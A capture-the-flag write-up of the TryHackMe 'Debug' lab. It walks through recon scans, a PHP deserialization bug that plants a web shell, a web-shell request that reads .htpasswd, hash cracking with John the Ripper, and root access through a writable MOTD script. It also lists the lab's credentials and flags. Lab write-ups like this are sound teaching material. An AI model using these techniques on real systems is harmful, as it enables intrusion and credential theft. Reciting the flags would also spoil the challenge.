# Debug - A TryHackMe Linux CTF

![Debug](images/{9C1B4C36-9539-440B-B9B7-C1A8A4881084}.png)

## Challenge

This machine covers PHP object deserialization, password cracking, and Linux
privilege escalation.

**Objectives:**

- Obtain `user.txt`
- Obtain `root.txt`

## 1. Initial Reconnaissance

I started with an Nmap scan of the target:

```bash
nmap 10.48.185.45
```

The result showed only SSH and HTTP:

```text
Starting Nmap 7.94SVN ( https://nmap.org ) at 2027-01-02 15:24 UTC
Nmap scan report for ip-10-48-185-45.ap-south-1.compute.internal (10.48.185.45)
Host is up (0.00019s latency).
Not shown: 998 closed tcp ports (reset)

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

There was no obvious application vulnerability on SSH, so I moved to HTTP.

## 2. Enumerating the Web Application

I enumerated directories with Gobuster:

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u 10.48.185.45
```

The scan found:

```text
/backup               (Status: 301) [Size: 313]
/grid                 (Status: 301) [Size: 311]
/less                 (Status: 301) [Size: 311]
/server-status        (Status: 403) [Size: 277]
```

The `/backup/` directory looked promising because it may contain source or
backup files.

## 3. Reviewing the Backup Files

Visiting `/backup/` showed an Apache directory listing:

```text
Index of /backup

[PARENTDIR] Parent Directory
[DIR]  grid/
       index.html.bak
       index.php.bak
[DIR]  javascripts/
[DIR]  less/
       readme.md
       style.css
```

The PHP backup was the most useful file. It contained an object with a
destructor that writes a message to a configured file:

```php
public function __destruct()
{
    file_put_contents(
        __DIR__ . '/' . $this->form_file,
        $this->message,
        FILE_APPEND
    );

    echo 'Your submission has been successfully saved!';
}
```

The page also exposed this debug code:

```php
// Leaving this for now... only for debug purposes... do not touch!

$debug = $_GET['debug'] ?? '';
$messageDebug = unserialize($debug);

$application = new FormSubmit;
$application->SaveMessage();
```

The important behavior was:

- The `debug` parameter came directly from a URL query string.
- Its value was passed to `unserialize()`.
- The resulting object controlled the output filename and contents.
- The destructor wrote the contents to the selected file.

This meant that a serialized PHP object could create a PHP file in the web
root.

## 4. Exploiting PHP Deserialization

I created a `FormSubmit` serialization where:

- `form_file` pointed to `test.php`
- `message` contained PHP command-execution code

I URL-encoded the serialized object and supplied it through the `debug`
parameter. The application wrote the payload to `test.php`.

Listing the web root through the resulting PHP file showed:

```text
total 72
drwxr-xr-x 6 www-data www-data 4096 Jan  2 11:24 .
drwxr-xr-x 3 root     root     4096 Mar  9 2021 ..
-rw-r--r-- 1 www-data www-data   44 Mar  9 2021 .htpasswd
-rw-r--r-- 1 www-data www-data 11321 Mar  9 2021 index.html
-rw-r--r-- 1 www-data www-data  6399 Mar  9 2021 index.php
-rw-r--r-- 1 www-data www-data 10371 Mar  9 2021 readme.md
-rw-r--r-- 1 www-data www-data 10371 Mar  9 2021 style.css
drwxr-xr-x 2 www-data www-data 4096 Mar  9 2021 javascripts
drwxr-xr-x 2 www-data www-data 4096 Mar  9 2021 less
drwxr-xr-x 2 www-data www-data 4096 Mar  9 2021 backup
drwxr-xr-x 2 www-data www-data 4096 Mar  9 2021 grid
-rw-r--r-- 1 www-data www-data   47 Jan  2 11:24 message.txt
-rw-r--r-- 1 www-data www-data   30 Jan  2 11:24 test.php
```

The web shell was now reachable as `test.php`.

## 5. Reading the Password Hash

One file stood out: `.htpasswd`. I used the web shell to read it:

```text
http://10.48.154.249/test.php?cmd=cat%20.htpasswd
```

The response was:

```text
james:$apr1$zPZMix2A$d8fBXH0em33bfI9UTt9Nq1
```

The Apache credential belonged to user `james`.

## 6. Cracking the Password

I saved the hash in `hash.txt` and ran John the Ripper with `rockyou.txt`:

```bash
john hash.txt --format=md5crypt --wordlist=/usr/share/wordlists/rockyou.txt
```

The cracked credential was:

```text
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3])
Will run 2 OpenMP threads

jamaica          (james)
```

The credentials were:

- Username: `james`
- Password: `jamaica`

## 7. Obtaining the User Flag

I connected to SSH:

```bash
ssh james@<target>
```

After entering the password `jamaica`, I was in the `james` account.

The user flag was in the home directory:

```bash
james@osboxes:~$ cat user.txt
7e37c84a66cc40b1c6bf700d08d28c20
```

**User flag:** `7e37c84a66cc40b1c6bf700d08d28c20`

## 8. Searching for the Privilege-Escalation Path

I checked the user's shell history:

```bash
james@osboxes:~$ cat .bash_history
```

```text
cd /home/james/
ls
cat Note-To-James.txt
ls
cd /etc/update-motd.d/
cd /root/
ls
nano id_rsa
chmod 600 id_rsa
ssh -i id_rsa root@10.250.0.12
```

I then read `Note-To-James.txt`:

```bash
james@osboxes:~$ cat Note-To-James.txt
```

The note explained the intended privilege-escalation mechanism:

```text
Dear James,

As you may already know, we are soon planning to submit this machine to THM's
CyberSecurity Platform! Crazy... Isn't it?

But there's still one thing I'd like you to do, before the submission.

Could you please make our ssh welcome message a bit more pretty... you know...
something beautiful :D

I gave you access to modify all these files :)

Oh and one last thing... You gotta hurry up! We don't have much time left
until the submission!

Best Regards,

root
```

The note referred to `/etc/update-motd.d/`, a Linux directory containing
scripts used to create the SSH welcome message.

## 9. Checking MOTD Script Permissions

I inspected the directory:

```bash
cd /etc/update-motd.d/
ls -la
```

```text
total 44
drwxr-xr-x   2 root root 4096 Mar 10 2021 .
drwxr-xr-x 134 root root 4096 Mar 10 2021 ..
-rwxrwxr-x   1 root james 1220 00-header
-rw-rw-rw-   1 root james    0 00-header.save
-rwxrwxr-x   1 root james 1157 10-help-text
-rwxrwxr-x   1 root james  299 90-updates-available
-rwxrwxr-x   1 root james  299 91-release-upgrade
-rwxrwxr-x   1 root james  144 98-fri
-rwxrwxr-x   1 root james  604 99-esm
```

The permissions showed that `james` could modify scripts in the directory.
MOTD scripts execute during login, so a writable script is useful here.

## 10. Escalating to Root

I used a writable MOTD script to arrange for a set-user-ID copy of `bash`.
After triggering the script through a login, I returned to `/tmp`:

```text
james@osboxes:/tmp$ ls
bash

james@osboxes:/tmp$ ./bash -p
bash-4.3# id
uid=1001(james) gid=1001(james) euid=0(root) groups=1001(james)
```

The effective UID was `0`, so the shell had root privileges.

I changed to `/root` and read the final flag:

```bash
bash-4.3# cd /root
bash-4.3# ls
root.txt

bash-4.3# cat root.txt
3c8c3d0fe758c320d158e32f68fabf4b
```

**Root flag:** `3c8c3d0fe758c320d158e32f68fabf4b`

## Flags

| Flag | Value |
|---|---|
| `user.txt` | `7e37c84a66cc40b1c6bf700d08d28c20` |
| `root.txt` | `3c8c3d0fe758c320d158e32f68fabf4b` |
